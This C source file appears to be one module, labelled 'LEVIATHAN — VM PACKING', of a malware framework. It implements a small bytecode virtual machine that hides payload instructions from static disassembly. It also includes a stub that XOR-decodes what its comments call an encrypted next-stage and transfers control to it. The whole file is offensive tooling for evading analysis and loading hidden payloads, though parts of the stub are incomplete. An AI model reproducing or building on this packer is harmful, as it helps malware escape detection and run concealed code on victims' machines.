/*
 * LEVIATHAN — VM PACKING
 * Wraps the payload in a custom mini-VM bytecode so static disassembly
 * shows only a VM dispatcher, not the real instructions. Each opcode is
 * a single byte; operands are inline. The unpacker is the VM loop below.
 *
 * Opcode table:
 *   0x00 NOP
 *   0x01 PUSH imm32        (4 bytes operand)
 *   0x02 POP
 *   0x03 ADD               (pops two, pushes sum)
 *   0x04 XOR               (pops two, pushes XOR)
 *   0x05 CALL addr32        (4 bytes operand — native call to absolute addr)
 *   0x06 JMP  addr32       (4 bytes operand)
 *   0x07 HLT
 *
 * The packer compiles a tiny stub into this bytecode; the VM interprets it.
 */

#include "../include/advanced.h"
#include <string.h>

#define LV_VM_STACK    256
#define LV_VM_CODE     4096

enum {
    VM_NOP = 0x00,
    VM_PUSH,
    VM_POP,
    VM_ADD,
    VM_XOR,
    VM_CALL,
    VM_JMP,
    VM_HLT
};

typedef struct {
    u8  code[LV_VM_CODE];
    u32 len;
    u32 pc;
    u64 stack[LV_VM_STACK];
    u32 sp;
    int halted;
} vm_ctx;

static void vm_push(vm_ctx *v, u64 val) {
    if (v->sp < LV_VM_STACK) v->stack[v->sp++] = val;
}
static u64 vm_pop(vm_ctx *v) {
    if (v->sp == 0) return 0;
    return v->stack[--v->sp];
}
static u32 vm_read_imm32(vm_ctx *v) {
    u32 r = 0;
    if (v->pc + 4 <= v->len) {
        r = *(u32 *)(v->code + v->pc);
        v->pc += 4;
    }
    return r;
}

static void vm_run(vm_ctx *v) {
    while (!v->halted && v->pc < v->len) {
        u8 op = v->code[v->pc++];
        switch (op) {
            case VM_NOP: break;
            case VM_PUSH: { u32 imm = vm_read_imm32(v); vm_push(v, imm); break; }
            case VM_POP:  { vm_pop(v); break; }
            case VM_ADD:  { u64 b = vm_pop(v), a = vm_pop(v); vm_push(v, a + b); break; }
            case VM_XOR:  { u64 b = vm_pop(v), a = vm_pop(v); vm_push(v, a ^ b); break; }
            case VM_CALL: {
                u32 addr = vm_read_imm32(v);
                if (addr) ((void (*)())addr)();
                break;
            }
            case VM_JMP: {
                u32 addr = vm_read_imm32(v);
                v->pc = addr;
                break;
            }
            case VM_HLT:
            default:
                v->halted = 1;
                break;
        }
    }
}

/* Compile a tiny payload stub into VM bytecode. The stub XOR-decodes a
 * 16-byte region (in real use that's the encrypted next-stage) and then
 * transfers control to it. */
static u32 vm_pack_stub(u8 *out, u32 max) {
    u32 p = 0;
    if (p + 1 > max) return 0;
    out[p++] = VM_PUSH;                         /* push decoded_addr */
    if (p + 5 > max) return 0;
    *(u32 *)(out + p) = 0x00404000; p += 4;
    if (p + 1 > max) return 0;
    out[p++] = VM_PUSH;                         /* push key */
    if (p + 5 > max) return 0;
    *(u32 *)(out + p) = 0xDEADBEEF; p += 4;
    if (p + 1 > max) return 0;
    out[p++] = VM_XOR;                          /* xor -> stack top = decoded */
    if (p + 1 > max) return 0;
    out[p++] = VM_CALL;                         /* call decoded_addr */
    if (p + 5 > max) return 0;
    *(u32 *)(out + p) = 0; p += 4;              /* patched at runtime */
    if (p + 1 > max) return 0;
    out[p++] = VM_HLT;
    return p;
}

void ad_vm_packing(void) {
    vm_ctx v;
    memset(&v, 0, sizeof(v));
    v.len = vm_pack_stub(v.code, sizeof(v.code));
    if (!v.len) return;
    vm_run(&v);

    g_state.mod_count = (g_state.mod_count + 1) & 0xFFFFFF;
}
